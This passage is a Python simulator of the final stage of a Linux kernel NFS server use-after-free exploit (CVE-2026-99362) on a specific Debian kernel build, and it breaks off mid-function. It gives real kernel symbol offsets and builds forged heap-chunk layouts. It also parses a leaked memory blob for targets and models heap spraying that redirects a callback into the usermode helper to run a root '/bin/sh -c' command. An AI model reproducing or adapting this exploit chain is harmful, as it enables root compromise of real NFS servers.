#!/usr/bin/env python3
"""model_d1final.py -- byte-exact model of the D1 end-game for CVE-2026-99362
on 5.10.0-46-cloud-amd64 (Debian 5.10.262-1).

Every kernel behaviour modelled here was read out of the *shipped* binaries:

  vmlinux-5.10.0-46-cloud-amd64 (linux-image-dbg 5.10.262-1)
    _text                       ffffffff81000000
    __list_del_entry_valid      _text+0x4fc410   (cold: +0x8986c2, all ud2)
    call_usermodehelper_exec_work  _text+0x9cdc0
    call_usermodehelper_exec_async _text+0x9d020
    "/bin/sh"                   _text+0x10753d1 (rodata)

  sunrpc.ko
    svc_xprt_init          +0x2e4a5   INIT_LIST_HEAD(xpt_users @0x1e0)
    svc_delete_xprt        +0x2ed80   inlines call_xpt_users + svc_xprt_put
    svc_xprt_put           +0x2eac0
    svc_xprt_free          +0x2e9b0

  nfsd.ko
    alloc_conn             +0x2f680   kmalloc(0x40), svc_xprt_get, cn_xprt@0x10
    nfsd4_init_conn        +0x324d0   cn_session@0x30, list_add se_conns@0x98,
                                      cb=nfsd4_conn_lost@0x2fe10,
                                      register_xpt_user -> list_add head
    nfsd4_conn_lost        +0x2fe10
    nfsd4_del_conns        +0x301c0

The instruction-level facts that the model reproduces literally:

  call_xpt_users (svc_delete_xprt+0xc3..0x127):
    r12 = xprt+0x1e0 ; r13 = xprt+0x70
    spin_lock(r13)
    loop: rax = *(xprt+0x1e0) ; if rax == r12 -> unlock+put
          rbp = u = *(xprt+0x1e0)              ; list_first_entry
          call __list_del_entry_valid(rbp)
          if (al) { rdx=u->next, rax=u->prev ; *(rdx+8)=rax ; *(rax)=rdx }
          rax = *(u+0x10)                      ; u->callback  (conn+0x28)
          u->next = u ; u->prev = u            ; list_del_init
          rdi = rbp ; call *rax
          jmp loop
    unlock ; svc_xprt_put(xprt) -> lock xadd -1 @xprt+0x10

  __list_del_entry_valid(e):
    next = *(e) ; prev = *(e+8)
    next==0 -> BUG ; prev==0 -> BUG ; next==POISON1 -> BUG ; prev==POISON2 -> BUG
    *(prev)   != e -> BUG          (prev->next)
    *(next+8) != e -> BUG          (next->prev)
    every cold path = printk + ud2  => fatal

  nfsd4_conn_lost(u):                      (u = conn+0x18)
    ses = *(u+0x18) ; clp = *(ses+0x30) ; r13 = clp+0x360
    spin_lock(r13)
    if (*(u-0x18) != u-0x18) {             (cn_persession not self-linked)
        __list_del_entry_valid(u-0x18)
        *(next+8) = prev ; *(prev) = next
        *u-0x18 = POISON1 ; *(u-0x10) = POISON2
        svc_xprt_put(*(u-8))               (cn_xprt)
        kfree(u-0x18)
    }
    nfsd4_probe_callback(clp) ; spin_unlock(r13)

  call_usermodehelper_exec_work(work=u):
    if (*(u+0x40) & 2) { ...kernel_sigaction/kernel_wait path... }
    else { kernel_thread(call_usermodehelper_exec_async, u, CLONE_PARENT|SIGCHLD)
           if (pid >= 0) return            <- no complete/init/cleanup/kfree
           else { *(u+0x44)=pid ; xchg 0x20 -> complete ; *(u+0x50) cleanup ;
                  kfree(u) } }              <- fatal (unaligned kfree)

  call_usermodehelper_exec_async(sub):
    if (*(sub+0x48)) ret = init(sub, cred)   <- must be 0
    commit_creds(prepare_kernel_cred(current))
    kernel_execve(*(sub+0x28), *(sub+0x30), *(sub+0x38))
    on failure: complete / cleanup / kfree(sub)

Usage:  python3 model_d1final.py            # full scenario suite + trace
        python3 model_d1final.py -q         # assertions only
"""

import sys

# ---------------------------------------------------------------------------
# Offsets
# ---------------------------------------------------------------------------
CN = 0x40                       # kmalloc-64
XP_REF, XP_FLAGS = 0x10, 0x38
XP_LIST, XP_SERVER, XP_LOCK, XP_USERS = 0x18, 0x40, 0x70, 0x1E0
XPT_CLOSE_BIT, XPT_DEAD_BIT = 2, 6          # include/linux/sunrpc/svc_xprt.h

C_PERS, C_XPRT, C_NX, C_PR = 0x00, 0x10, 0x18, 0x20
C_CB, C_SES, C_FLAGS = 0x28, 0x30, 0x38

SE_CLIENT, SE_CONNS = 0x30, 0x98
CL_LOCK = 0x360

# subprocess_info, relative to u = conn + 0x18
SI_COMPLETE, SI_PATH, SI_ARGV, SI_ENVP = 0x20, 0x28, 0x30, 0x38
SI_WAIT, SI_RETVAL, SI_INIT, SI_CLEANUP, SI_DATA = 0x40, 0x44, 0x48, 0x50, 0x58

POISON1, POISON2 = 0xDEAD000000000100, 0xDEAD000000000122
UMH_WAIT_PROC = 2

KTEXT = 0xFFFF_FFFF_8100_0000
OFF_CUMH = 0x9_CDC0
OFF_ASYNC = 0x9_D020
OFF_SH = 0x107_53D1
OFF_CONNLOST = 0x2FE10                  # nfsd.ko text (module range, not _text)
MODLO, MODHI = 0xFFFF_FFFF_C000_0000, 0xFFFF_FFFF_F000_0000
HLO, HHI = 0xFFFF_8000_0000_0000, 0xFFFF_C900_0000_0000


class Bug(Exception):
    """fatal list corruption -> printk + ud2 (CONFIG_DEBUG_LIST)."""


class Fault(Exception):
    """wild access / wild call."""


# ---------------------------------------------------------------------------
# memory
# ---------------------------------------------------------------------------
class Mem:
    def __init__(self):
        self.pg = {}
        self.names = {}                  # page -> symbolic name (text/rodata)
        self.text = {}                   # callable address -> name

    # -- mapping -----------------------------------------------------------
    def map(self, addr, size, name=None):
        p = addr & ~0xFFF
        for a in range(p, (addr + size + 0xFFF) & ~0xFFF, 0x1000):
            self.pg.setdefault(a, bytearray(0x1000))
            if name:
                self.names[a] = name
        return addr

    def unmap(self, addr, size=CN):
        p = addr & ~0xFFF
        for a in range(p, (addr + size + 0xFFF) & ~0xFFF, 0x1000):
            self.pg.pop(a, None)
            self.names.pop(a, None)

    def _at(self, addr, n=1):
        p = addr & ~0xFFF
        pg = self.pg.get(p)
        if pg is None:
            self.fault(addr, n)
        off = addr - p
        if off + n > 0x1000:
            self.fault(addr, n)
        return pg, off

    def fault(self, addr, n=1):
        nm = self.names.get((addr - n) & ~0xFFF) or "unmapped"
        raise Fault("access to %#x (%d byte%s) in %s page" %
                    (addr, n, "" if n == 1 else "s", nm))

    # -- accessors ---------------------------------------------------------
    def get(self, addr, n):
        pg, off = self._at(addr, n)
        return bytes(pg[off:off + n])

    def q(self, addr):
        return int.from_bytes(self.get(addr, 8), "little")

    def d(self, addr):
        return int.from_bytes(self.get(addr, 4), "little")

    def b(self, addr):
        return self.get(addr, 1)[0]

    def put(self, addr, data):
        pg, off = self._at(addr, len(data))
        pg[off:off + len(data)] = data

    def wq(self, addr, v):
        self.put(addr, (v & (2 ** 64 - 1)).to_bytes(8, "little"))

    def wd(self, addr, v):
        self.put(addr, (v & 0xFFFF_FFFF).to_bytes(4, "little"))

    def cstr(self, addr, limit=128):
        out = b""
        while len(out) < limit:
            c = self.get(addr + len(out), 1)
            if c == b"\0":
                return out
            out += c
        return out

    def call(self, addr, *args):
        fn = self.text.get(addr)
        if fn is None:
            raise Fault("wild call to %#x" % addr)
        return fn(*args)


# ---------------------------------------------------------------------------
# list primitives, exactly as __list_del_entry_valid / list_add implement them
# ---------------------------------------------------------------------------
def valid_del(m, e):
    nxt = m.q(e)
    prv = m.q(e + 8)
    if nxt == 0:
        raise Bug("list_del corruption, %#x->next is NULL" % e)
    if prv == 0:
        raise Bug("list_del corruption, %#x->prev is NULL" % e)
    if nxt == POISON1:
        raise Bug("list_del corruption, %#x->next is LIST_POISON1" % e)
    if prv == POISON2:
        raise Bug("list_del corruption, %#x->prev is LIST_POISON2" % e)
    if m.q(prv) != e:
        raise Bug("list_del corruption, %#x->prev->next is %#x, but should be %#x"
                  % (e, m.q(prv), e))
    if m.q(nxt + 8) != e:
        raise Bug("list_del corruption, %#x->next->prev is %#x, but should be %#x"
                  % (e, m.q(nxt + 8), e))


def list_add_head(m, new, head):
    nxt = m.q(head)
    m.wq(new, nxt)
    m.wq(new + 8, head)
    m.wq(nxt + 8, new)
    m.wq(head, new)


def list_del(m, e, poison=True):
    nxt, prv = m.q(e), m.q(e + 8)
    m.wq(prv, nxt)
    m.wq(nxt + 8, prv)
    if poison:
        m.wq(e, POISON1)
        m.wq(e + 8, POISON2)


def list_del_init(m, e):
    nxt, prv = m.q(e), m.q(e + 8)
    m.wq(prv, nxt)
    m.wq(nxt + 8, prv)
    m.wq(e, e)
    m.wq(e + 8, e)


def list_init(m, head):
    m.wq(head, head)
    m.wq(head + 8, head)


def list_empty(m, head):
    return m.q(head) == head


# ---------------------------------------------------------------------------
# kernel objects
# ---------------------------------------------------------------------------
class Lab:
    def __init__(self, slide=0x3B00_0000, trace=True):
        self.m = Mem()
        self.slide = slide
        self.T = trace
        self.mem = 0xFFFF_8880_0000_0000          # direct map
        self.next_va = self.mem
        self.log = []
        self.execs = []
        self.threads = []
        self.kfree_bytes = 0

        # kernel text / rodata
        self.CUMH = KTEXT + slide + OFF_CUMH
        self.ASYNC = KTEXT + slide + OFF_ASYNC
        self.SH = KTEXT + slide + OFF_SH
        self.m.map(self.CUMH, 0x100, "vmlinux .text")
        self.m.text[self.CUMH] = self.umh_exec_work
        self.m.text[self.ASYNC] = self.umh_exec_async
        self.m.map(self.SH, 0x20, "vmlinux .rodata")
        self.m.put(self.SH, b"/bin/sh\0")
        self.CONNLOST = 0xFFFF_FFFF_C0_300000 + OFF_CONNLOST   # module addr
        self.m.map(self.CONNLOST, 0x100, "nfsd.ko .text")
        self.m.text[self.CONNLOST] = self.nfsd4_conn_lost
        self.RETFN = KTEXT + slide + 0x1_000000     # 'ret'-only gadget (fallback)
        self.m.map(self.RETFN, 0x100, "vmlinux .text")
        self.m.text[self.RETFN] = lambda *a: None

    # -- logging -----------------------------------------------------------
    def out(self, *a):
        s = " ".join(str(x) for x in a)
        self.log.append(s)
        if self.T:
            print(s)

    def region(self, size, name):
        a = self.next_va
        self.next_va += (size + 0xFFF) & ~0xFFF
        self.m.map(a, size, name)
        return a

    # -- objects -----------------------------------------------------------
    def new_client(self):
        clp = self.region(0x400, "nfs4_client")
        self.m.wd(clp + CL_LOCK, 0)
        return clp

    def new_xprt(self):
        x = self.region(0x400, "svc_xprt")
        self.m.wq(x + XP_REF, 1)
        self.m.wq(x + XP_FLAGS, 0)
        self.m.wd(x + XP_LOCK, 0)
        self.m.wq(x + XP_SERVER, self.region(0x100, "svc_serv"))
        list_init(self.m, x + XP_USERS)
        list_init(self.m, x + XP_LIST)
        return x

    def new_session(self, clp):
        ses = self.region(0x200, "nfsd4_session")
        self.m.wq(ses + SE_CLIENT, clp)
        list_init(self.m, ses + SE_CONNS)
        return ses

    def kmalloc64(self, pool):
        if not pool.free:
            raise Fault("kmalloc-64 page exhausted")
        return pool.free.pop()                  # LIFO

    def kfree64(self, pool, addr):
        pool.free.append(addr)                  # LIFO push

    # ---- alloc_conn + nfsd4_init_conn -----------------------------------
    def alloc_conn(self, pool, xprt, clp):
        c = self.kmalloc64(pool)
        self.m.put(c, bytes(CN))                # INIT_ON_ALLOC
        self.m.wq(xprt + XP_REF, self.m.q(xprt + XP_REF) + 1)   # svc_xprt_get
        self.m.wq(c + C_XPRT, xprt)
        self.m.wq(c + C_FLAGS, 0)
        list_init(self.m, c + C_NX)             # INIT_LIST_HEAD(u.list)
        return c

    def init_conn(self, conn, ses):
        clp = self.m.q(ses + SE_CLIENT)
        # nfsd4_hash_conn -> __nfsd4_hash_conn (list_add at head of se_conns)
        self.m.wq(conn + C_SES, ses)
        list_add_head(self.m, conn + C_PERS, ses + SE_CONNS)
        # nfsd4_register_conn
        self.m.wq(conn + C_CB, self.CONNLOST)
        xprt = self.m.q(conn + C_XPRT)
        r = self.register_xpt_user(xprt, conn + C_NX)
        if r:                                   # -ENOTCONN: already down
            self.nfsd4_conn_lost(conn + C_NX)
        return r

    def register_xpt_user(self, xprt, u):
        if self.m.q(xprt + XP_FLAGS) >> XPT_CLOSE_BIT & 1:
            return -107                              # -ENOTCONN (XPT_CLOSE)
        list_add_head(self.m, u, xprt + XP_USERS)
        return 0

    def unregister_xpt_user(self, xprt, u):
        list_del_init(self.m, u)

    def free_conn(self, conn):
        self.svc_xprt_put(self.m.q(conn + C_XPRT))
        self.kfree64(self.pool_of(conn), conn)

    def pool_of(self, _addr):
        return self.pools[0]

    # ---- svc_xprt refcounting -------------------------------------------
    def svc_xprt_put(self, x):
        self.m.wq(x + XP_REF, self.m.q(x + XP_REF) - 1)
        if self.m.q(x + XP_REF) == 0:
            self.out("   svc_xprt_free(%#x)" % x)
            self.m.unmap(x, 0x400)

    # ---- the walk --------------------------------------------------------
    def call_xpt_users(self, x):
        head = x + XP_USERS
        self.out("   call_xpt_users(xprt=%#x): head=%#x lock=%#x ref=%d"
                 % (x, head, x + XP_LOCK, self.m.q(x + XP_REF)))
        n = 0
        while not list_empty(self.m, head):
            n += 1
            u = self.m.q(head)
            self.out("   [%d] u=%#x conn=%#x  head->next=%#x head->prev=%#x"
                     % (n, u, u - C_NX, self.m.q(head), self.m.q(head + 8)))
            valid_del(self.m, u)
            nxt, prv = self.m.q(u), self.m.q(u + 8)
            self.out("       __list_del_entry_valid OK: prev(%#x)->next==u, "
                     "next(%#x)->prev==u" % (prv, nxt))
            m_ = self.m
            m_.wq(prv, nxt)
            m_.wq(nxt + 8, prv)
            cb = self.m.q(u + 0x10)
            self.m.wq(u, u)
            self.m.wq(u + 8, u)
            self.out("       unlink: head->next=%#x -> callback %#x(rdi=%#x)"
                     % (self.m.q(head), cb, u))
            self.m.call(cb, u)
        self.out("   head empty -> spin_unlock, svc_xprt_put(%#x)" % x)

    def svc_delete_xprt(self, x):
        self.out("svc_delete_xprt(%#x)" % x)
        f = self.m.q(x + XP_FLAGS)
        if f >> XPT_DEAD_BIT & 1:
            self.out("   XPT_DEAD already set -> return (one shot)")
            return
        self.m.wq(x + XP_FLAGS, f | (1 << XPT_DEAD_BIT))
        bc = x + 0x200                          # xpt_bc_xprt (NULL for us)
        assert self.m.q(bc) == 0
        self.call_xpt_users(x)
        self.svc_xprt_put(x)

    # ---- the real conn callback -----------------------------------------
    def nfsd4_conn_lost(self, u):
        conn = u - C_NX
        ses = self.m.q(conn + C_SES)
        clp = self.m.q(ses + SE_CLIENT)
        self.out("       nfsd4_conn_lost(conn=%#x) ses=%#x clp=%#x"
                 % (conn, ses, clp))
        self.m.wd(clp + CL_LOCK, 1)             # cl_lock
        if not list_empty(self.m, conn + C_PERS):
            valid_del(self.m, conn + C_PERS)
            list_del(self.m, conn + C_PERS)
            self.free_conn(conn)
        self.m.wd(clp + CL_LOCK, 0)

    # ---- usermodehelper --------------------------------------------------
    def umh_exec_work(self, work):
        sub = work
        self.out("       call_usermodehelper_exec_work(work=%#x) wait=%#x"
                 % (sub, self.m.d(sub + SI_WAIT)))
        if self.m.d(sub + SI_WAIT) & UMH_WAIT_PROC:
            raise Fault("UMH_WAIT_PROC path (kernel_wait) not modelled")
        self.out("       -> kernel_thread(exec_async, %#x, CLONE_PARENT|SIGCHLD)"
                 % sub)
        self.threads.append(sub)                # runs concurrently, later

    def umh_exec_async(self, sub):
        self.out("   [kernel_thread] call_usermodehelper_exec_async(%#x)" % sub)
        init = self.m.q(sub + SI_INIT)
        if init:
            self.out("       init=%#x -> would be CALLED with (sub, cred) "
                     "(fatal unless it is a real umh init)" % init)
            self.m.call(init, sub)
        path = self.m.q(sub + SI_PATH)
        argv = self.m.q(sub + SI_ARGV)
        envp = self.m.q(sub + SI_ENVP)
        p = self.m.cstr(path)
        av = []
        if argv:
            i = 0
            while True:
                q = self.m.q(argv + 8 * i)
                if q == 0:
                    break
                av.append(self.m.cstr(q))
                i += 1
        ev = []
        if envp:
            i = 0
            while True:
                q = self.m.q(envp + 8 * i)
                if q == 0:
                    break
                ev.append(self.m.cstr(q))
                i += 1
        self.out("       path=%#x %r argv=%#x %r envp=%#x %r"
                 % (path, p, argv, [x.decode("latin1") for x in av],
                    envp, [x.decode("latin1") for x in ev]))
        if p != b"/bin/sh":
            raise Fault("exec of %r" % p)
        self.execs.append((p, av, ev))
        self.out("       => ROOT EXEC %s" % " ".join(x.decode("latin1")
                                                    for x in av))

    def run_threads(self):
        n = len(self.threads)
        for sub in self.threads:
            self.umh_exec_async(sub)
        self.threads = self.threads[n:]


# ---------------------------------------------------------------------------
# kmalloc-64 page + per-CPU freelist model
# ---------------------------------------------------------------------------
class Page64:
    def __init__(self, lab, base, free_order):
        self.lab, self.base = lab, base
        lab.m.map(base, 0x1000, "kmalloc-64 slab")
        self.free = [base + i * CN for i in free_order]

    def chunks(self):
        return [self.base + i * CN for i in range(64)]


# ---------------------------------------------------------------------------
# THE SPEC: three 64-byte blobs
# ---------------------------------------------------------------------------
def layout_A(pers, persp, xp, nx, pr, cumh, stamp=0):
    """conn chunk A (also subprocess_info base = A+0x18).

    0x00 cn_persession.next   real (from the leak)
    0x08 cn_persession.prev   real
    0x10 cn_xprt              real
    0x18 u.list.next          real (xp+0x1e0 for a singleton xpt_users)
    0x20 u.list.prev          real
    0x28 u.callback           call_usermodehelper_exec_work
    0x30 cn_session           stamp<<32  (never read again: see notes)
    0x38 cn_flags = 0         == sub_info->complete (must be 0)
    """
    b = bytearray(CN)
    assert pers & 7 == 0 and persp & 7 == 0 and xp & 7 == 0 and cumh & 7 == 0
    assert nx & 7 == 0 and pr & 7 == 0
    b[0x00:0x08] = pers.to_bytes(8, "little")
    b[0x08:0x10] = persp.to_bytes(8, "little")
    b[0x10:0x18] = xp.to_bytes(8, "little")
    b[0x18:0x20] = nx.to_bytes(8, "little")
    b[0x20:0x28] = pr.to_bytes(8, "little")
    b[0x28:0x30] = cumh.to_bytes(8, "little")
    b[0x30:0x34] = (0).to_bytes(4, "little")
    b[0x34:0x38] = (stamp & 0xFFFF_FFFF).to_bytes(4, "little")
    b[0x38:0x40] = bytes(8)
    return bytes(b)


def layout_S(t, sh, stamp=0):
    """chunk S = A+0x40 = sub_info+0x28: path/argv/envp/wait/retval/init/..."""
    b = bytearray(CN)
    b[0x00:0x08] = sh.to_bytes(8, "little")     # path
    b[0x08:0x10] = t.to_bytes(8, "little")      # argv
    b[0x10:0x18] = (t + 0x18).to_bytes(8, "little")  # envp -> {NULL}
    b[0x18:0x20] = bytes(8)                     # wait=0 retval=0
    b[0x20:0x28] = bytes(8)                     # init = NULL
    b[0x28:0x30] = bytes(8)                     # cleanup = NULL
    b[0x30:0x38] = bytes(8)                     # data = NULL
    b[0x38:0x40] = (stamp & 0xFFFF_FFFF_FFFF_FFFF).to_bytes(8, "little")
    return bytes(b)


def layout_T(t, sh, cmd, stamp=0):
    """chunk T = A+0x80: argv[] array, "-c", command string."""
    if b"\x00" in cmd:
        raise ValueError("command contains NUL")
    if 0x23 + len(cmd) + 1 > 0x38:
        raise ValueError("command too long: %d (max 20)" % len(cmd))
    b = bytearray(CN)
    b[0x00:0x08] = sh.to_bytes(8, "little")     # argv[0] "/bin/sh"
    b[0x08:0x10] = (t + 0x20).to_bytes(8, "little")   # argv[1] "-c"
    b[0x10:0x18] = (t + 0x23).to_bytes(8, "little")   # argv[2] cmd
    b[0x18:0x20] = bytes(8)                     # argv[3]=NULL, envp[0]=NULL
    b[0x20:0x23] = b"-c\x00"
    b[0x23:0x23 + len(cmd)] = cmd
    b[0x38:0x40] = (stamp & 0xFFFF_FFFF_FFFF_FFFF).to_bytes(8, "little")
    return bytes(b)


# ---------------------------------------------------------------------------
# the candidate test an exploit runs on a leaked blob (task 3)
# ---------------------------------------------------------------------------
def is_conn(blob, o):
    if o < 0 or o + CN > len(blob):
        return None
    cb = int.from_bytes(blob[o + C_CB:o + C_CB + 8], "little")
    xp = int.from_bytes(blob[o + C_XPRT:o + C_XPRT + 8], "little")
    se = int.from_bytes(blob[o + C_SES:o + C_SES + 8], "little")
    fl = int.from_bytes(blob[o + C_FLAGS:o + C_FLAGS + 4], "little")
    if not (MODLO <= cb < MODHI):
        return None
    if not (HLO <= xp < HHI and HLO <= se < HHI):
        return None
    if fl > 3:
        return None
    return dict(o=o, xp=xp, ses=se,
                nx=int.from_bytes(blob[o + C_NX:o + C_NX + 8], "little"),
                pr=int.from_bytes(blob[o + C_PR:o + C_PR + 8], "little"),
                pers=int.from_bytes(blob[o:o + 8], "little"),
                persp=int.from_bytes(blob[o + 8:o + 16], "little"),
                cb=cb)


def _chain(conns, xp, base):
    """Verify that the whole xpt_users chain of `xp` is visible in the blob.

    Returns (order, why) with order = chain offsets, newest first.  Verifiable
    from the conn side alone: every entry links to the head or to another conn
    of the same xprt, exactly one conn has prev==head (newest) and one has
    next==head (oldest), and the next-walk from the newest visits them all.
    """
    head = xp + XP_USERS
    group = [o for o, c in conns.items() if c["xp"] == xp]
    newest = [o for o in group if conns[o]["pr"] == head]
    oldest = [o for o in group if conns[o]["nx"] == head]
    if len(newest) != 1:
        return None, "%d conns with prev==head" % len(newest)
    if len(oldest) != 1:
        return None, "%d conns with next==head" % len(oldest)
    order, cur, seen = [], newest[0], set()
    while True:
        if cur in seen:
            return None, "cycle at %#x" % (base + cur)
        seen.add(cur)
        order.append(cur)
        nx = conns[cur]["nx"]
        if nx == head:
            break
        nxt = nx - C_NX - base
        if nxt not in conns or conns[nxt]["xp"] != xp:
            return None, "chain leaves the group/window at %#x" % nx
        if conns[nxt]["pr"] != base + cur + C_NX:
            return None, ("backlink broken: conn@%#x ->prev %#x != %#x"
                          % (base + nxt, conns[nxt]["pr"], base + cur + C_NX))
        cur = nxt
    if len(order) != len(group):
        return None, ("%d conn(s) of this xprt outside the chain"
                      % (len(group) - len(order)))
    return order, "ok"


def find_triple(blob, base):
    """Return (A, S, T, info) for the best candidate, or (None, why).

    Conditions, all checkable from the leaked blob alone:
      * A is a conn record of xprt X whose whole xpt_users chain is visible;
      * A's u.list.next / u.list.prev are real (we copy them verbatim);
      * S = A+0x40 and T = A+0x80 are conn-shaped chunks of a DIFFERENT xprt
        (so they are allocated and provably not on X's xpt_users), the two
        chunks we are going to overwrite.
    """
    conns = {}
    for o in range(0, len(blob) - CN + 1, 8):
        c = is_conn(blob, o)
        if c:
            conns[o] = c
    if not conns:
        return None, "no conn-shaped record in the blob"
    reasons = []
    for xp in sorted({c["xp"] for c in conns.values()}):
        order, why = _chain(conns, xp, base)
        if order is None:
            if len([1 for c in conns.values() if c["xp"] == xp]) > 1:
                reasons.append("xprt %#x: %s" % (xp, why))
            continue
        for pos, o in enumerate(order):
            if o + 2 * CN > len(blob):
                reasons.append("A=%#x too close to the window end"
                               % (base + o))
                continue
            ok = True
            for k in (1, 2):
                d = conns.get(o + k * CN)
                if d is None:
                    reasons.append("A=%#x: A+%#x not conn-shaped (plain or "
                                   "free chunk -> cannot prove allocated)"
                                   % (base + o, k * CN))
                    ok = False
                    break
                if d["xp"] == xp:
                    reasons.append("A=%#x: A+%#x is a conn of X itself "
                                   "(an xpt_users entry)" % (base + o, k * CN))
                    ok = False
                    break
                if d["pers"] == POISON1:
                    reasons.append("A=%#x: A+%#x already freed by "
                                   "nfsd4_conn_lost" % (base + o, k * CN))
                    ok = False
                    break
            if ok:
                return ((base + o, base + o + CN, base + o + 2 * CN,
                         dict(cA=conns[o], order=[base + x for x in order],
                              pos=pos, n=len(order))), "ok")
    return None, "; ".join(reasons[:4]) or "no candidate"


# ---------------------------------------------------------------------------
def dump(lab, addr, n=CN):
    return lab.m.get(addr, n)


def hexblob(b):
    return b.hex()


class Exploit:
    """Drives the three free+spray phases and the trigger.

    `phase()` models ONE nfsd RPC:
        SEQUENCE, PUTFH, DESTROY_SESSION(vehicle)   <- kfree(target)
        then N x OPEN(CLAIM_FH, NOCREATE, unique 64-byte owner)
    kfree and every kmalloc therefore run on the same thread/CPU (same RPC),
    so the per-CPU SLUB freelist is LIFO-exact: the first OPEN gets the chunk
    that was just freed.
    """

    def __init__(self, lab, page, xprt, verbose=True):
        self.lab, self.page, self.xprt = lab, page, xprt
        self.verbose = verbose
        self.stamp = 0

    def kfree(self, addr):
        assert addr in self.page.chunks(), "target outside the modelled page"
        self.lab.kfree64(self.page, addr)
        self.lab.out("   kfree(%#x)  [cred kfree inside DESTROY_SESSION]" % addr)

    def phase(self, target, blob, opens, stamp_at, stamp_len=4):
        """kfree(target) then `opens` x OPEN, in one RPC."""
        b = bytearray(blob)
        for i in range(opens):
            c = bytearray(b)
            c[stamp_at:stamp_at + stamp_len] = (
                (0x1000 + self.stamp + i) & ((1 << (8 * stamp_len)) - 1)
            ).to_bytes(stamp_len, "little")
            if not self.page.free:
                self.lab.out("   OPEN#%d: kmalloc-64 page exhausted" % i)
                break
            if i == 0:
                self.kfree(target)
            chunk = self.lab.kmalloc64(self.page)      # kmemdup(owner, 64)
            self.lab.m.put(chunk, bytes(c))
            if self.verbose:
                self.lab.out("   OPEN#%d owner-name -> chunk %#x%s"
                             % (i, chunk, "   <= the freed target" if chunk == target else ""))
        self.stamp += opens
        return self.page

    def trigger(self):
        self.lab.out("close(socket) -> svc_xprt_put/close -> svc_delete_xprt(%#x)"
                     % self.xprt)
        self.lab.svc_delete_xprt(self.xprt)


# ---------------------------------------------------------------------------
# scenario plumbing
# ---------------------------------------------------------------------------
PAGE64 = 0xFFFF_8881_0030_0000


def build_world(spec="XWW", page_base=PAGE64, sessions_per_xprt=1):
    """spec[i] is 'X' or 'W': which transport the conn in chunk i belongs to.

    Conns are registered in increasing chunk index, so xpt_users is ordered
    newest-first = highest chunk first.  Each 'X'/'W' conn gets its own
    session (se_conns singleton) unless sessions_per_xprt > 1.
    """
    lab = Lab(trace=True)
    clp = lab.new_client()
    X = lab.new_xprt()
    W = lab.new_xprt()
    page = Page64(lab, page_base, list(range(63, -1, -1)))
    lab.pools = [page]
    sesX = lab.new_session(clp)
    sesW = lab.new_session(clp)
    xc, wc, sess = [], [], {}
    for i, ch in enumerate(spec):
        if ch == "X":
            s = sesX if (not xc or sessions_per_xprt > 1) else lab.new_session(clp)
            c = lab.alloc_conn(page, X, clp)
            lab.init_conn(c, s)
            xc.append(c)
        elif ch == "W":
            s = sesW if (not wc or sessions_per_xprt > 1) else lab.new_session(clp)
            c = lab.alloc_conn(page, W, clp)
            lab.init_conn(c, s)
            wc.append(c)
        else:
            lab.kmalloc64(page)                       # some other kmalloc-64
    lab.out("[setup] spec=%s" % spec)
    lab.out("[setup] X=%#x xpt_users=%#x ref=%d  conns(chunk order)=%s"
            % (X, X + XP_USERS, lab.m.q(X + XP_REF), ["%#x" % c for c in xc]))
    lab.out("[setup] W=%#x conns(chunk order)=%s"
            % (W, ["%#x" % c for c in wc]))
    spin_xprt(lab, X)
    return lab, page, X, W, xc, wc


def spin_xprt(lab, x, name="X"):
    head = x + XP_USERS
    cur, out = lab.m.q(head), []
    while cur != head and len(out) < 32:
        out.append(cur - C_NX)
        cur = lab.m.q(cur)
    lab.out("   %s xpt_users (newest first): %s"
            % (name, " -> ".join("%#x" % a for a in out) or "<empty>"))


def blob_of(lab, page):
    return lab.m.get(page.base, 0x1000)


# ---------------------------------------------------------------------------
# SCENARIOS
# ---------------------------------------------------------------------------
def sc_reference(suite, quiet):
    """Full D1 end-game: singleton xprt, S/T conns of W, 3 phases, trigger."""
    lab, page, X, W, xc, wc = build_world("XWW")
    A = xc[0]
    S, T = A + CN, A + 2 * CN
    assert [S, T] == wc
    blob = blob_of(lab, page)
    triple, why = find_triple(blob, page.base)
    suite.check(bool(triple) and triple[0] == A and triple[1] == S
                and triple[2] == T,
                "find_triple -> A=%s S=%s T=%s (%s)"
                % tuple(["%#x" % x for x in triple[:3]] + [why]) if triple
                else "find_triple failed: " + why)
    cA = triple[3]["cA"]
    cumh, sh = lab.CUMH, lab.SH
    blobA = layout_A(cA["pers"], cA["persp"], cA["xp"], cA["nx"], cA["pr"], cumh)
    blobS = layout_S(T, sh)
    blobT = layout_T(T, sh, b"id>/srv/nfs/shared/r")
    lab.out("[spec] A(%#x) = %s" % (A, hexblob(blobA)))
    lab.out("[spec] S(%#x) = %s" % (S, hexblob(blobS)))
    lab.out("[spec] T(%#x) = %s" % (T, hexblob(blobT)))
    ex = Exploit(lab, page, X)
    ex.phase(S, blobS, 8, 0x38, 8)
    ex.phase(T, blobT, 8, 0x38, 8)
    ex.phase(A, blobA, 8, 0x34, 4)
    got = bytearray(lab.m.get(A, CN))
    exp = bytearray(blobA)
    got[0x34:0x38] = exp[0x34:0x38] = bytes(4)      # ignore the per-OPEN stamp
    suite.check(bytes(got) == bytes(exp),
                "A holds layout_A before the trigger (stamp masked)")
    suite.check(lab.m.get(S, CN)[:8] == sh.to_bytes(8, "little"), "S holds layout_S")
    suite.check(lab.m.get(T, CN)[:8] == sh.to_bytes(8, "little"), "T holds layout_T")
    suite.check(lab.m.q(X + XP_USERS) == A + C_NX,
                "X->xpt_users still points at the forged A")
    ex.trigger()
    lab.run_threads()
    suite.check(len(lab.execs) == 1 and lab.execs[0][1][1] == b"-c",
                "exactly one exec: /bin/sh -c id>/srv/nfs/shared/r")
    suite.check(list_empty(lab.m, X + XP_USERS), "xpt_users empty after the walk")
    suite.check(lab.m.q(X + XP_REF) == 1, "svc_xprt_put: refcount leaked at 1 "
                "(A's own ref is never dropped)")
    suite.check(lab.m.q(A + C_NX) == A + C_NX, "A's u.list self-linked by list_del_init")
    return lab


def _prev_case(suite, pos, forge, tag):
    """A at `pos` of the 3-conn list of X; forge in {'none','prev','next'}."""
    lab, page, X, W, xc, wc = build_world("XWWXWWXWW")
    A = xc[pos]                                  # 0=oldest 1=middle 2=newest
    S, T = A + CN, A + 2 * CN
    order = [xc[2], xc[1], xc[0]]
    lab.out("[case] A=%#x at position %d of 3 (newest-first %s)"
            % (A, 3 - pos, " ".join("%#x" % c for c in order)))
    b = bytearray(layout_A(lab.m.q(A + C_PERS), lab.m.q(A + C_PERS + 8), X,
                           lab.m.q(A + C_NX), lab.m.q(A + C_PR), lab.CUMH))
    lab.out("[case] real u.list = next %#x prev %#x ; head %#x"
